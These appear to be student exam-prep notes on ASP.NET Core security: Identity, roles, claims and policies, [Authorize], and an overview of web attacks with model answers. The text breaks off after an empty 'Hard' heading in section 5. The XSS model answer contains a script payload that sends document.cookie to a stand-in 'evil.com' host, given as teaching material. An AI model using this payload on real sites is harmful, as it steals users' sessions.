# Unit 8: hands-on notes (securing applications)

We haven't built security into the `learning` app yet, so every topic here is still ⏳ (to do). Each section uses a **Student** example that extends that app. The code was run in throwaway projects: a copy of the MVC template with cookie login, a small Identity app on SQLite, and a console app that really runs the SQL injection. Where you see "**Seen when run**", that's real output. The full theory is in [1-guide.md](1-guide.md); the harder practice set is in [3-mock-questions.md](3-mock-questions.md).

**Marks:** ✅ must know · 👍 should know · 🙂 good to know · ⏭️ beyond the exam.

Security is asked **in every paper**: usually one short question on roles/policies and one on an attack (SQL injection, XSS, CSRF or open redirect).

## Contents

1. [Authentication vs authorization](#1-authentication-vs-authorization-) 👍
2. [ASP.NET Core Identity](#2-aspnet-core-identity-) 👍
3. [Roles, claims and policies](#3-roles-claims-and-policies-) ✅
4. [Securing controllers and actions: `[Authorize]`, `[AllowAnonymous]`](#4-securing-controllers-and-actions-) ✅
5. [Web app vulnerabilities: the four attacks at a glance](#5-web-app-vulnerabilities-the-four-attacks-at-a-glance-) ✅
6. [SQL injection](#6-sql-injection-) ✅
7. [Cross-site scripting (XSS)](#7-cross-site-scripting-xss-) ✅
8. [Cross-site request forgery (CSRF)](#8-cross-site-request-forgery-csrf-) 👍
9. [Open redirect](#9-open-redirect-) ✅
10. [Past questions, year by year](#10-past-questions-year-by-year)

---

## 1. Authentication vs authorization ⏳

> **Exam:** 👍. Not asked on its own yet, but it is the opening line of every roles/policies and Identity answer. Learn the table and what happens on failure.

### Concepts

#### The two questions

| | Authentication (AuthN) | Authorization (AuthZ) |
|---|---|---|
| Question | **Who are you?** | **What may you do?** |
| Order | First | Second (needs to know who you are) |
| Checked with | Password, OTP, token, Google login | Roles, claims, policies |
| ASP.NET Core piece | `AddAuthentication()` + `app.UseAuthentication()` | `AddAuthorization()` + `app.UseAuthorization()` + `[Authorize]` |
| Failure in an API | **401** Unauthorized ("log in first") | **403** Forbidden ("you're logged in, but no") |
| Failure in MVC with cookie login | redirect to the **login page** | redirect to the **access denied page** |

**Analogy:** at a college exam hall, showing your **admit card** is authentication (you are Ram, roll 21). The invigilator checking that roll 21 belongs in **this** room is authorization.

#### What actually happens in a request

```
Request → UseRouting → UseAuthentication → UseAuthorization → controller action
                       reads the cookie,     reads [Authorize] on the
                       fills HttpContext.User  action, checks User against it
```

- `UseAuthentication()` must come **before** `UseAuthorization()`. If you swap them, `User` is still empty when the check runs, so every protected page sends you to login.
- After authentication, the logged-in user is `HttpContext.User` (in a controller just `User`), a `ClaimsPrincipal`: a bag of claims such as `Name = ram`, `Role = Admin`.

**Seen when run** (scratch MVC app with cookie login, `StudentController` marked `[Authorize]`):

```
GET /Student/Create            (not logged in)
→ 302 Location: /Account/Login?ReturnUrl=%2FStudent%2FCreate        ← authentication failed

GET /Student/Delete/5          (logged in as ram, not Admin)
→ 302 Location: /Account/AccessDenied?ReturnUrl=%2FStudent%2FDelete%2F5   ← authorization failed
```

The status codes 401 and 403 are still what's happening underneath. The cookie handler turns them into friendly redirects for browsers.

#### Setting up cookie authentication (no database)

```csharp
using Microsoft.AspNetCore.Authentication.Cookies;

// Program.cs: services
builder.Services.AddControllersWithViews();
builder.Services.AddAuthentication(CookieAuthenticationDefaults.AuthenticationScheme)
    .AddCookie(options =>
    {
        options.LoginPath = "/Account/Login";
        options.AccessDeniedPath = "/Account/AccessDenied";
    });

// Program.cs: pipeline
app.UseRouting();
app.UseAuthentication();     // who are you?
app.UseAuthorization();      // what may you do?
```

Logging in = building a `ClaimsPrincipal` and calling `SignInAsync`, which writes the encrypted `.AspNetCore.Cookies` cookie:

```csharp
[HttpPost]
public async Task<IActionResult> Login(string name, string? returnUrl)
{
    // (a real app checks the password here; Identity does that for you, §2)
    List<Claim> claims = new List<Claim>();
    claims.Add(new Claim(ClaimTypes.Name, name));
    if (name == "admin") claims.Add(new Claim(ClaimTypes.Role, "Admin"));

    ClaimsIdentity identity = new ClaimsIdentity(claims, CookieAuthenticationDefaults.AuthenticationScheme);
    ClaimsPrincipal principal = new ClaimsPrincipal(identity);
    await HttpContext.SignInAsync(CookieAuthenticationDefaults.AuthenticationScheme, principal);

    if (Url.IsLocalUrl(returnUrl)) return Redirect(returnUrl);       // §9
    return RedirectToAction("Index", "Student");
}
```

**Laravel:** `Auth::attempt([...])` + the `web` **guard** (session) is authentication; Gates and Policies are authorization. In ASP.NET Core a guard is called an **authentication scheme** (cookie, JWT bearer, Google...). Laravel's `auth` middleware is `[Authorize]`; `Auth::user()` is `User`.

**Exam line:** *Authentication verifies the identity of a user (who you are); authorization decides what an authenticated user is allowed to access (what you can do). Authentication always comes first; its failure gives 401, authorization failure gives 403.*

### Questions on this topic

**Quick checks**

1. A logged-in student opens an admin-only page. Is that an authentication or an authorization failure, and which status code?
   <details><summary>Answer</summary>Authorization. The server knows who they are but they lack permission: 403 Forbidden (with cookie login in MVC, a redirect to the access denied page).</details>
2. What does `UseAuthentication()` put into `HttpContext.User`?
   <details><summary>Answer</summary>A <code>ClaimsPrincipal</code> built from the cookie (or token): the user's claims, such as name and roles. If no one is logged in, it's an empty, unauthenticated principal.</details>

**Exam-style**

- **(Not asked alone; typical opener)** Differentiate authentication and authorization. (3 marks)
  <details><summary>Model answer</summary>

  Authentication confirms **who** the user is, using credentials such as a password, OTP or token. Authorization decides **what** that identified user may access, using roles, claims or policies. Authentication happens first; authorization needs its result. In ASP.NET Core, `app.UseAuthentication()` reads the cookie or token and fills `HttpContext.User`, then `app.UseAuthorization()` checks `[Authorize]` rules against it. A failed authentication returns 401 (or redirects to the login page); a failed authorization returns 403 (or the access denied page). Example: logging in as Ram is authentication; Ram being refused the Delete Student page because he isn't an Admin is authorization.
  </details>

**Hard**

- A developer writes `app.UseAuthorization(); app.UseAuthentication();` (swapped). Ram logs in successfully and the cookie is set. What does he see when he opens a page marked `[Authorize]`, and why?
  <details><summary>Answer</summary>He is sent back to the login page every time (a login loop). When the authorization middleware runs, authentication hasn't read the cookie yet, so <code>User</code> is anonymous and <code>[Authorize]</code> fails with a "challenge", which the cookie handler turns into a redirect to login. Order must be routing → authentication → authorization.</details>

---

## 2. ASP.NET Core Identity ⏳

> **Exam:** 👍. Model B12 ("adding authentication and configuring services"). Learn the six setup steps, the three manager classes and the registration code.

### Concepts

#### What Identity is

Identity is a ready-made **membership system**: it stores users and roles in database tables and gives you classes to register, log in, hash passwords, lock out accounts, manage roles and claims, and add two-factor or Google/Facebook login.

Without it you'd write all of §1's login code yourself, plus password hashing and a Users table. Identity does it on top of EF Core (Unit 5).

| Class | Does | Laravel equivalent |
|---|---|---|
| `IdentityUser` | the user row (Id, UserName, Email, PasswordHash...) | `App\Models\User` |
| `IdentityRole` | a role row ("Admin") | (Spatie permission package) |
| `UserManager<IdentityUser>` | create users, check passwords, add roles/claims | `User::create`, `Hash::make` |
| `SignInManager<IdentityUser>` | log in / out (writes the cookie) | `Auth::attempt`, `Auth::logout` |
| `RoleManager<IdentityRole>` | create and find roles | Spatie `Role::create` |
| `IdentityDbContext` | a `DbContext` that already has the Identity tables | the `users` migration |

#### The six steps

| Step | What | Code |
|---|---|---|
| 1 | Install the package | `dotnet add package Microsoft.AspNetCore.Identity.EntityFrameworkCore` (+ a provider, e.g. `...EntityFrameworkCore.SqlServer`) |
| 2 | Context inherits `IdentityDbContext` | below |
| 3 | Register DbContext + Identity | below |
| 4 | Middleware | `app.UseAuthentication();` then `app.UseAuthorization();` |
| 5 | Create the tables | `dotnet ef migrations add Identity` → `dotnet ef database update` |
| 6 | Use the managers in an `AccountController` | below |

```csharp
// Data/AppDbContext.cs
using Microsoft.AspNetCore.Identity;
using Microsoft.AspNetCore.Identity.EntityFrameworkCore;
using Microsoft.EntityFrameworkCore;

public class AppDbContext : IdentityDbContext<IdentityUser>
{
    public AppDbContext(DbContextOptions<AppDbContext> options) : base(options) { }

    public DbSet<Student> Students { get; set; }     // your own tables sit beside Identity's
}
```

```csharp
// Program.cs
builder.Services.AddDbContext<AppDbContext>(options =>
    options.UseSqlServer(builder.Configuration.GetConnectionString("Default")));

builder.Services.AddIdentity<IdentityUser, IdentityRole>()
    .AddEntityFrameworkStores<AppDbContext>()     // store users/roles with EF Core
    .AddDefaultTokenProviders();                  // tokens for password reset, email confirm

builder.Services.AddControllersWithViews();
var app = builder.Build();

app.UseRouting();
app.UseAuthentication();
app.UseAuthorization();
```

Optional: change the password rules.

```csharp
builder.Services.Configure<IdentityOptions>(options =>
{
    options.Password.RequiredLength = 8;
    options.Lockout.MaxFailedAccessAttempts = 5;
});
```

#### Register and login actions

```csharp
public class AccountController : Controller
{
    private readonly UserManager<IdentityUser> _userManager;
    private readonly SignInManager<IdentityUser> _signInManager;

    public AccountController(UserManager<IdentityUser> userManager, SignInManager<IdentityUser> signInManager)
    {
        _userManager = userManager;            // both come from DI (Unit 4 §12)
        _signInManager = signInManager;
    }

    [HttpPost]
    [ValidateAntiForgeryToken]
    public async Task<IActionResult> Register(string email, string password)
    {
        IdentityUser user = new IdentityUser();
        user.UserName = email;
        user.Email = email;

        IdentityResult result = await _userManager.CreateAsync(user, password);   // hashes the password
        if (result.Succeeded)
        {
            await _signInManager.SignInAsync(user, isPersistent: false);
            return RedirectToAction("Index", "Home");
        }
        foreach (IdentityError error in result.Errors)
        {
            ModelState.AddModelError("", error.Description);
        }
        return View();
    }

    [HttpPost]
    [ValidateAntiForgeryToken]
    public async Task<IActionResult> Login(string email, string password, string? returnUrl)
    {
        Microsoft.AspNetCore.Identity.SignInResult result =
            await _signInManager.PasswordSignInAsync(email, password, isPersistent: false, lockoutOnFailure: true);
        if (result.Succeeded)
        {
            if (Url.IsLocalUrl(returnUrl)) return Redirect(returnUrl);
            return RedirectToAction("Index", "Home");
        }
        ModelState.AddModelError("", "Invalid login");
        return View();
    }

    [HttpPost]
    [ValidateAntiForgeryToken]
    public async Task<IActionResult> Logout()
    {
        await _signInManager.SignOutAsync();
        return RedirectToAction("Index", "Home");
    }
}
```

(`SignInResult` is written in full because MVC also has a class with that name.)

**Seen when run** (Identity on SQLite, `EnsureCreated()` instead of migrations):

```
Weak password "123": False  PasswordTooShort | PasswordRequiresNonAlphanumeric | PasswordRequiresLower | PasswordRequiresUpper
Strong password "Ram@12345": True
Stored hash starts: AQAAAAIAAYagAAAAEMJU...        ← a salted PBKDF2 hash, never the password
Roles: Admin
Claims: Department=HR
Tables: AspNetRoles, AspNetRoleClaims, AspNetUsers, AspNetUserClaims, AspNetUserLogins, AspNetUserRoles, AspNetUserTokens
```

So by default a password needs 6+ characters, an uppercase, a lowercase, a digit and a symbol.

**Laravel:** Breeze/Jetstream scaffold the same thing. `Hash::make` uses bcrypt; Identity uses PBKDF2 with a salt. Both store only the hash.

🙂 `AddDefaultIdentity<IdentityUser>()` + `AddDefaultUI()` gives ready-made Razor Pages for login/register at `/Identity/Account/Login` (like `php artisan breeze:install`).

**Exam line:** *ASP.NET Core Identity is a membership API that adds user registration, login, password hashing, roles, claims, lockout, two-factor and external logins, storing its data through EF Core in `AspNet*` tables. It is configured with `AddIdentity<IdentityUser, IdentityRole>().AddEntityFrameworkStores<AppDbContext>()` and used through `UserManager`, `SignInManager` and `RoleManager`.*

#### Shorter syntax

| Long form | Short form |
|---|---|
| `IdentityUser user = new IdentityUser(); user.UserName = email; user.Email = email;` | `var user = new IdentityUser { UserName = email, Email = email };` |
| `foreach (IdentityError error in result.Errors) { ModelState.AddModelError("", error.Description); }` | same loop with `var error` |
| constructor assigning `_userManager` | primary constructor: `public class AccountController(UserManager<IdentityUser> userManager, ...) : Controller` |

### Questions on this topic

**Quick checks**

1. Which class would you call to (a) create a user, (b) log a user in, (c) create the "Admin" role?
   <details><summary>Answer</summary>(a) <code>UserManager.CreateAsync</code> (b) <code>SignInManager.PasswordSignInAsync</code> (c) <code>RoleManager.CreateAsync(new IdentityRole("Admin"))</code>.</details>
2. Why does `AppDbContext` inherit `IdentityDbContext` instead of `DbContext`?
   <details><summary>Answer</summary><code>IdentityDbContext</code> already contains the <code>DbSet</code>s and table setup for users, roles, claims, logins and tokens, so the migration creates the <code>AspNet*</code> tables. You still add your own <code>DbSet</code>s.</details>
3. Does the `AspNetUsers` table hold the password?
   <details><summary>Answer</summary>No. It holds <code>PasswordHash</code>, a salted hash. <code>PasswordSignInAsync</code> hashes the typed password and compares.</details>

**Exam-style**

- **Model B12:** Explain ASP.NET Core Identity. How do you add authentication to an application and configure the Identity services? (5 marks)
  <details><summary>Model answer</summary>

  **Identity** is ASP.NET Core's membership system. It provides registration, login/logout, salted password hashing, roles, claims, account lockout, email confirmation, password reset, two-factor and external (Google, Facebook) logins. It stores data through EF Core in tables such as `AspNetUsers`, `AspNetRoles` and `AspNetUserRoles`.

  **Steps**
  1. Install `Microsoft.AspNetCore.Identity.EntityFrameworkCore` and a database provider.
  2. Make the context inherit `IdentityDbContext<IdentityUser>`.
  3. Register services in `Program.cs`:
  ```csharp
  builder.Services.AddDbContext<AppDbContext>(o => o.UseSqlServer(conn));
  builder.Services.AddIdentity<IdentityUser, IdentityRole>()
      .AddEntityFrameworkStores<AppDbContext>()
      .AddDefaultTokenProviders();
  ```
  4. Add `app.UseAuthentication();` before `app.UseAuthorization();`.
  5. Run `dotnet ef migrations add Identity` and `dotnet ef database update`.
  6. Inject `UserManager` (create users, roles, claims) and `SignInManager` (login) into an `AccountController`:
  ```csharp
  var r = await _signInManager.PasswordSignInAsync(email, password, false, true);
  if (r.Succeeded) return RedirectToAction("Index", "Home");
  ```
  7. Protect pages with `[Authorize]`. Optionally configure `IdentityOptions` (password length, lockout).
  </details>

**Hard**

- Ram registers with the password `ram123`. `CreateAsync` returns, the code calls `SignInAsync` without checking `result.Succeeded`, and redirects home. What goes wrong?
  <details><summary>Answer</summary><code>ram123</code> fails the default rules (no uppercase, no symbol), so the user was <b>not</b> saved and has no Id. Signing in a user that doesn't exist in the database gives a broken or failing login, and Ram never sees why. Always check <code>result.Succeeded</code> and show <code>result.Errors</code> through <code>ModelState</code>.</details>

---

## 3. Roles, claims and policies ⏳

> **Exam:** ✅. 2079 B4 (assigning roles, claims, policies), 2080 B8 (define claim and policy), 2081 B8 (roles vs policies): **three years running**. Learn the three definitions, the "roles vs policies" table and the code to assign and use each.

### Concepts

#### Three words, one student

Take Sita, a teacher at the college.

| Term | Meaning | Sita's example | Stored in (Identity) |
|---|---|---|---|
| **Role** | a **group** the user belongs to | `Teacher` | `AspNetRoles` + `AspNetUserRoles` |
| **Claim** | a **name-value fact** about the user | `Department = HR`, `DateOfBirth = 1990-04-02` | `AspNetUserClaims` |
| **Policy** | a **named rule** built from requirements on roles, claims or custom code | `"HROnly"`: must have claim `Department = HR` | code in `Program.cs` |

A role is actually stored as a claim too (`ClaimTypes.Role = "Teacher"`). That's why `[Authorize(Roles = ...)]` works with plain cookie login in §1.

**Analogy:** a role is the **badge colour** (staff, visitor); claims are the **details printed on the ID card** (department, date of birth); a policy is the **rule at the door** ("HR staff over 18 only").

#### Assigning roles and claims (Identity)

```csharp
// e.g. in a seeding method or an admin action
if (!await roleManager.RoleExistsAsync("Admin"))
{
    await roleManager.CreateAsync(new IdentityRole("Admin"));
}

IdentityUser? user = await userManager.FindByEmailAsync("sita@college.edu");
if (user != null)
{
    await userManager.AddToRoleAsync(user, "Admin");                         // role
    await userManager.AddClaimAsync(user, new Claim("Department", "HR"));    // claim
}
```

When Sita logs in, `SignInManager` puts her roles and claims into the cookie, so `User.IsInRole("Admin")` and `User.FindFirst("Department")` work in any controller.

#### Defining policies

```csharp
builder.Services.AddAuthorization(options =>
{
    // role-based policy
    options.AddPolicy("AdminOnly", policy => policy.RequireRole("Admin"));

    // claim-based policy
    options.AddPolicy("HROnly", policy => policy.RequireClaim("Department", "HR"));

    // several requirements = ALL must pass
    options.AddPolicy("HRManager", policy =>
    {
        policy.RequireRole("Manager");
        policy.RequireClaim("Department", "HR");
    });

    // custom logic
    options.AddPolicy("Adult", policy => policy.RequireAssertion(context =>
    {
        Claim? dob = context.User.FindFirst("DateOfBirth");
        if (dob == null) return false;
        DateTime birth = DateTime.Parse(dob.Value);
        return birth.AddYears(18) <= DateTime.Today;
    }));
});
```

Using them:

```csharp
[Authorize(Roles = "Admin")]       // role check written on the action
public IActionResult Delete(int id) { ... }

[Authorize(Policy = "HROnly")]     // policy, defined once in Program.cs
public IActionResult Salary() { ... }
```

**Seen when run** (cookie login, three users):

| User | Claims in cookie | `/Student/Delete/5` (Roles = Admin) | `/Student/Salary` (Policy HROnly) |
|---|---|---|---|
| ram | Name | → AccessDenied | → AccessDenied |
| admin | Name, Role=Admin | `Deleted 5` | (not tried) |
| sita | Name, Department=HR | → AccessDenied | `Salary sheet` |

#### Roles vs policies

| Roles | Policies |
|---|---|
| Check **group membership** only | Check roles, claims, or **any custom logic** |
| `[Authorize(Roles = "Admin")]` | `[Authorize(Policy = "HROnly")]` |
| Simple, coarse-grained | Flexible, fine-grained |
| Role names repeated on many actions | Rule written **once** in `Program.cs`, named |
| Changing the rule = edit every attribute | Changing the rule = edit one policy |
| Can't express "age ≥ 18" or "own department" | Can (`RequireAssertion` or a custom requirement) |

Policies are the modern way; a role check is just one kind of policy requirement (`RequireRole`).

#### Laravel comparison

| Laravel | ASP.NET Core |
|---|---|
| `Gate::define('hr-only', fn($u) => $u->department === 'HR')` | `options.AddPolicy("HROnly", p => p.RequireClaim("Department", "HR"))` |
| `->middleware('can:hr-only')` / `$this->authorize(...)` | `[Authorize(Policy = "HROnly")]` |
| `@can('hr-only') ... @endcan` in Blade | `@if (User.HasClaim("Department", "HR")) { ... }` (or inject `IAuthorizationService`) |
| Policy **class** for a model (`PostPolicy::update`) | resource-based authorization with `IAuthorizationService.AuthorizeAsync(User, post, "EditPolicy")` 🙂 |

**Exam lines:**
- *A role is a named group of users that share permissions.*
- *A claim is a name-value pair that states a fact about the user, issued by a trusted party, e.g. `Department = HR`.*
- *A policy is a named authorization rule made of one or more requirements (roles, claims or custom logic), registered with `AddAuthorization` and applied with `[Authorize(Policy = "...")]`.*

#### Shorter syntax

| Long form | Short form |
|---|---|
| `if (dob == null) return false;` ... | `context.User.HasClaim(c => c.Type == "DateOfBirth")` inside the lambda |
| `options.AddPolicy("A", policy => policy.RequireRole("Admin"));` | .NET 7+: `builder.Services.AddAuthorizationBuilder().AddPolicy("A", p => p.RequireRole("Admin"));` |

### Questions on this topic

**Quick checks**

1. Is "Teacher" a role or a claim? Is "Department = HR"?
   <details><summary>Answer</summary>"Teacher" is a group, so a role. "Department = HR" is a name-value fact, so a claim.</details>
2. A policy has `RequireRole("Manager")` and `RequireClaim("Department", "HR")`. Does a Manager from IT pass?
   <details><summary>Answer</summary>No. All requirements of one policy must pass (AND).</details>
3. Where are policies defined, and where are they used?
   <details><summary>Answer</summary>Defined in <code>Program.cs</code> inside <code>AddAuthorization(options =&gt; options.AddPolicy(...))</code>; used with <code>[Authorize(Policy = "Name")]</code> on a controller or action.</details>

**Exam-style**

- **2079 B4:** How do you assign roles, claims and policies? Explain with an example. (5 marks)
  <details><summary>Model answer</summary>

  A **role** groups users (Admin, Teacher); a **claim** is a name-value fact about a user (`Department = HR`); a **policy** is a named rule over roles, claims or custom logic.

  **Assign a role and a claim** (Identity):
  ```csharp
  if (!await roleManager.RoleExistsAsync("Admin"))
      await roleManager.CreateAsync(new IdentityRole("Admin"));
  await userManager.AddToRoleAsync(user, "Admin");
  await userManager.AddClaimAsync(user, new Claim("Department", "HR"));
  ```
  **Define policies** in `Program.cs`:
  ```csharp
  builder.Services.AddAuthorization(options =>
  {
      options.AddPolicy("AdminOnly", p => p.RequireRole("Admin"));
      options.AddPolicy("HROnly",    p => p.RequireClaim("Department", "HR"));
  });
  ```
  **Apply** them:
  ```csharp
  [Authorize(Roles = "Admin")]   public IActionResult Delete(int id) { ... }
  [Authorize(Policy = "HROnly")] public IActionResult Salary()       { ... }
  ```
  When the user logs in, the roles and claims go into the authentication cookie; `UseAuthorization()` compares them with the attribute and returns 403 (access denied) if they don't match.
  </details>

- **2080 B8 (part):** Define claim and policy for authorization. (2–3 marks)
  <details><summary>Model answer</summary>

  A **claim** is a key-value statement about the user, issued by a trusted source at login, e.g. `Email = ram@x.com`, `Department = HR`, `DateOfBirth = 2005-01-10`. Claims travel in the user's cookie or token as part of `ClaimsPrincipal`.
  A **policy** is a named set of requirements that a user must satisfy to be authorized. It is registered once with `options.AddPolicy("HROnly", p => p.RequireClaim("Department", "HR"))` and applied with `[Authorize(Policy = "HROnly")]`. Requirements can be roles, claims or custom code (`RequireAssertion`).
  </details>

- **2081 B8 (part):** Differentiate between roles and policies. (2–3 marks)
  <details><summary>Model answer</summary>

  | Roles | Policies |
  |---|---|
  | Check only group membership | Check roles, claims or custom logic |
  | `[Authorize(Roles = "Admin")]` | `[Authorize(Policy = "AdminOnly")]` |
  | Coarse-grained | Fine-grained |
  | Role names repeated across actions | Rule defined once in `Program.cs` |
  | Can't express conditions like "age ≥ 18" | Can, via `RequireAssertion` / custom requirements |

  A role check is itself one kind of policy requirement (`RequireRole`).
  </details>

**Hard**

- Write a policy so that only users aged 18+ can open `Student/Exam`, using a `DateOfBirth` claim. Why can't a role do this well?
  <details><summary>Answer</summary>The <code>"Adult"</code> policy above with <code>RequireAssertion</code>, then <code>[Authorize(Policy = "Adult")]</code> on the action. A role is a fixed group: you'd have to move every user into an "Adult" role on their 18th birthday. A policy computes the answer from the claim at request time.</details>

---

## 4. Securing controllers and actions ⏳

> **Exam:** ✅. 2082 B12 (admin role can create, update and delete any article). Learn where `[Authorize]` goes, how `Roles = "A,B"` differs from two attributes, and `[AllowAnonymous]`.

### Concepts

#### The attributes

| Attribute | Where | Effect |
|---|---|---|
| `[Authorize]` | controller or action | must be **logged in** |
| `[Authorize(Roles = "Admin")]` | controller or action | logged in **and** in role Admin |
| `[Authorize(Roles = "Admin,Teacher")]` | | Admin **or** Teacher |
| `[Authorize(Roles = "Admin")]` + `[Authorize(Roles = "Teacher")]` | two attributes | Admin **and** Teacher |
| `[Authorize(Policy = "HROnly")]` | | the policy must pass (§3) |
| `[AllowAnonymous]` | action (or controller) | **skips all** authorization, even a class-level `[Authorize]` |

**Rule of thumb:** put `[Authorize]` on the **controller** (secure by default), then open the few public actions with `[AllowAnonymous]`. Forgetting the attribute on one new action is the most common mistake; class-level protects it automatically.

🙂 To protect the **whole app**: `builder.Services.AddAuthorization(o => o.FallbackPolicy = new AuthorizationPolicyBuilder().RequireAuthenticatedUser().Build());`

#### Our `StudentController`, secured

```csharp
using Microsoft.AspNetCore.Authorization;

[Authorize]                                  // every action needs login...
public class StudentController : Controller
{
    [AllowAnonymous]                         // ...except the list
    public IActionResult Index() { ... }

    [HttpGet]
    public IActionResult Create() { ... }    // any logged-in user

    [HttpPost]
    [ValidateAntiForgeryToken]               // §8
    public IActionResult Create(Student student) { ... }

    [HttpPost]
    [Authorize(Roles = "Admin")]             // login AND Admin
    public IActionResult Delete(int id) { ... }
}
```

**Seen when run:**

```
anonymous  GET /Student/Index   → 200 "Student list (public)"
anonymous  GET /Student/Create  → 302 /Account/Login?ReturnUrl=%2FStudent%2FCreate
ram        GET /Student/Delete/5 → 302 /Account/AccessDenied?...
admin      GET /Student/Delete/5 → 200 "Deleted 5"
```

#### Checking in code instead of an attribute

```csharp
public IActionResult Edit(int id)
{
    if (User.IsInRole("Admin"))
    {
        // admins see extra fields
    }
    string? name = User.Identity?.Name;
    ...
}
```

In a Razor view: `@if (User.IsInRole("Admin")) { <button>Delete</button> }`. **Hiding the button is not security.** The action must still have `[Authorize(Roles = "Admin")]`, because anyone can send the POST by hand.

**Laravel:**

| Laravel | ASP.NET Core |
|---|---|
| `Route::middleware('auth')->group(...)` | `[Authorize]` on the controller |
| `->withoutMiddleware('auth')` / route outside the group | `[AllowAnonymous]` |
| `->middleware('role:admin')` (Spatie) | `[Authorize(Roles = "Admin")]` |
| `@auth ... @endauth` | `@if (User.Identity!.IsAuthenticated)` |

**Exam line:** *The `[Authorize]` attribute restricts a controller or action to authenticated users, optionally filtered by `Roles` or `Policy`; `[AllowAnonymous]` overrides it for selected actions.*

### Questions on this topic

**Quick checks**

1. `[Authorize(Roles = "Admin,Teacher")]`: can a Teacher who is not an Admin get in?
   <details><summary>Answer</summary>Yes. A comma means OR. Two separate attributes would mean AND.</details>
2. The controller has `[Authorize(Roles = "Admin")]` and `Index` has `[AllowAnonymous]`. Can an anonymous visitor open `Index`?
   <details><summary>Answer</summary>Yes. <code>[AllowAnonymous]</code> skips all authorization for that action.</details>

**Exam-style**

- **2082 B12 (part):** Write code so that only the admin role can create, update and delete any article. (5 marks)
  <details><summary>Model answer</summary>

  Assumes Identity is set up (§2), the Admin role exists, and `AppDbContext` has `DbSet<Article> Articles`.

  ```csharp
  // Program.cs
  builder.Services.AddIdentity<IdentityUser, IdentityRole>()
      .AddEntityFrameworkStores<AppDbContext>();
  ...
  app.UseAuthentication();
  app.UseAuthorization();
  ```

  ```csharp
  [Authorize(Roles = "Admin")]                 // only Admin for every action...
  public class ArticleController : Controller
  {
      private readonly AppDbContext _db;
      public ArticleController(AppDbContext db) { _db = db; }

      [AllowAnonymous]                         // ...but anyone may read
      public IActionResult Index()
      {
          List<Article> articles = _db.Articles.ToList();
          return View(articles);
      }

      [HttpGet]
      public IActionResult Create() { return View(); }

      [HttpPost]
      [ValidateAntiForgeryToken]
      public IActionResult Create(Article article)
      {
          if (!ModelState.IsValid) return View(article);
          _db.Articles.Add(article);
          _db.SaveChanges();
          return RedirectToAction("Index");
      }

      [HttpPost]
      [ValidateAntiForgeryToken]
      public IActionResult Edit(Article article)
      {
          if (!ModelState.IsValid) return View(article);
          _db.Articles.Update(article);
          _db.SaveChanges();
          return RedirectToAction("Index");
      }

      [HttpPost]
      [ValidateAntiForgeryToken]
      public IActionResult Delete(int id)
      {
          Article? article = _db.Articles.Find(id);
          if (article == null) return NotFound();
          _db.Articles.Remove(article);
          _db.SaveChanges();
          return RedirectToAction("Index");
      }
  }
  ```

  The admin role is assigned once with `await userManager.AddToRoleAsync(user, "Admin");`. A non-admin who posts to Create/Edit/Delete gets 403 (redirect to access denied); an anonymous user is sent to the login page.
  </details>
  <!-- compiled (dotnet build) in the Identity scratch app; not run against a database -->

**Hard**

- `[Authorize]` is on `PostController.Edit(int id)`. Ram changes `/Post/Edit/5` to `/Post/Edit/6` and edits Hari's post. Name the flaw and fix it; admins may edit any post.
  <details><summary>Answer</summary>

  **Broken access control / insecure direct object reference (IDOR):** the attribute only checks "logged in", not "owns this post". Load the post and check ownership:
  ```csharp
  Post? post = _db.Posts.Find(id);
  if (post == null) return NotFound();
  string? userId = User.FindFirstValue(ClaimTypes.NameIdentifier);
  if (post.OwnerId != userId && !User.IsInRole("Admin")) return Forbid();
  ```
  (The Laravel equivalent is a `PostPolicy::update` method; in ASP.NET Core the tidy version is resource-based authorization with <code>IAuthorizationService</code>.)
  </details>

---

## 5. Web app vulnerabilities: the four attacks at a glance ⏳

> **Exam:** ✅. 2079 A2 (part, long: "vulnerabilities in web applications, with an XSS case"). Learn the table; §6 to §9 give each row in depth.

### Concepts

#### The table to draw

| Attack | Root cause | What the attacker gets | Main ASP.NET Core defence |
|---|---|---|---|
| **SQL injection** | user input joined into SQL text | reads/changes/deletes the database, logs in as anyone | parameters, EF Core LINQ |
| **XSS** | user input printed into HTML without encoding | runs JavaScript in other users' browsers (steals sessions) | Razor's automatic encoding; avoid `Html.Raw` |
| **CSRF** | browser sends cookies automatically with any request | makes a logged-in user perform an action | anti-forgery token, `[ValidateAntiForgeryToken]` |
| **Open redirect** | redirecting to a URL from the request unchecked | a trusted link that lands on a phishing site | `Url.IsLocalUrl`, `LocalRedirect` |

**Pattern:** three of the four are "**treating data as code**": SQL injection (data → SQL), XSS (data → HTML/JS). CSRF and open redirect are "**trusting the request too much**".

#### Other vulnerabilities to name (from OWASP Top 10)

| Vulnerability | One-line example | Defence |
|---|---|---|
| Broken access control | `/Post/Edit/6` edits someone else's post (§4 Hard) | `[Authorize]` + ownership checks |
| Broken authentication | weak passwords, no lockout | Identity password rules, lockout, 2FA |
| Sensitive data exposure | passwords in plain text, HTTP not HTTPS | hashing, `UseHttpsRedirection`, `UseHsts` |
| Security misconfiguration | detailed error page in production | `UseExceptionHandler` outside Development |

**Laravel:** the same list; Laravel's defaults (Eloquent bindings, `{{ }}`, `VerifyCsrfToken`, `redirect()->intended()`) cover the same four.

**Exam line:** *A web application vulnerability is a weakness that lets an attacker make the app act against its users or owner; the main ones are injection, XSS, CSRF, open redirect, broken authentication/access control and sensitive data exposure.*

### Questions on this topic

**Quick checks**

1. Which two attacks are both "data treated as code"?
   <details><summary>Answer</summary>SQL injection (input becomes SQL) and XSS (input becomes HTML/JavaScript).</details>
2. Which attack depends on the browser sending cookies automatically?
   <details><summary>Answer</summary>CSRF.</details>

**Exam-style**

- **2079 A2 (part, long):** What are the common vulnerabilities in web applications? Explain an XSS attack with a case. (≈5 marks of the long question)
  <details><summary>Model answer</summary>

  Common vulnerabilities: **SQL injection** (input changes a query), **cross-site scripting** (attacker's script runs in a victim's browser), **CSRF** (a logged-in user's browser is tricked into sending a request), **open redirect** (a trusted URL forwards to a malicious site), plus **broken authentication / access control**, **sensitive data exposure** and **security misconfiguration**. (Draw the four-row table above.)

  **XSS case:** the college site lets students comment on notices. An attacker posts:
  ```html
  <script>fetch('https://evil.com/steal?c=' + document.cookie)</script>
  ```
  If the page prints comments without encoding, every student who opens the notice runs this script, and their session cookie is sent to the attacker, who can then act as them. This is **stored** XSS.

  **Prevention in ASP.NET Core:** Razor encodes every `@` expression, so the comment is displayed as text (`&lt;script&gt;...`). Never use `@Html.Raw` on user input; validate input; mark cookies `HttpOnly` so scripts can't read them; add a Content-Security-Policy header.
  </details>

**Hard**

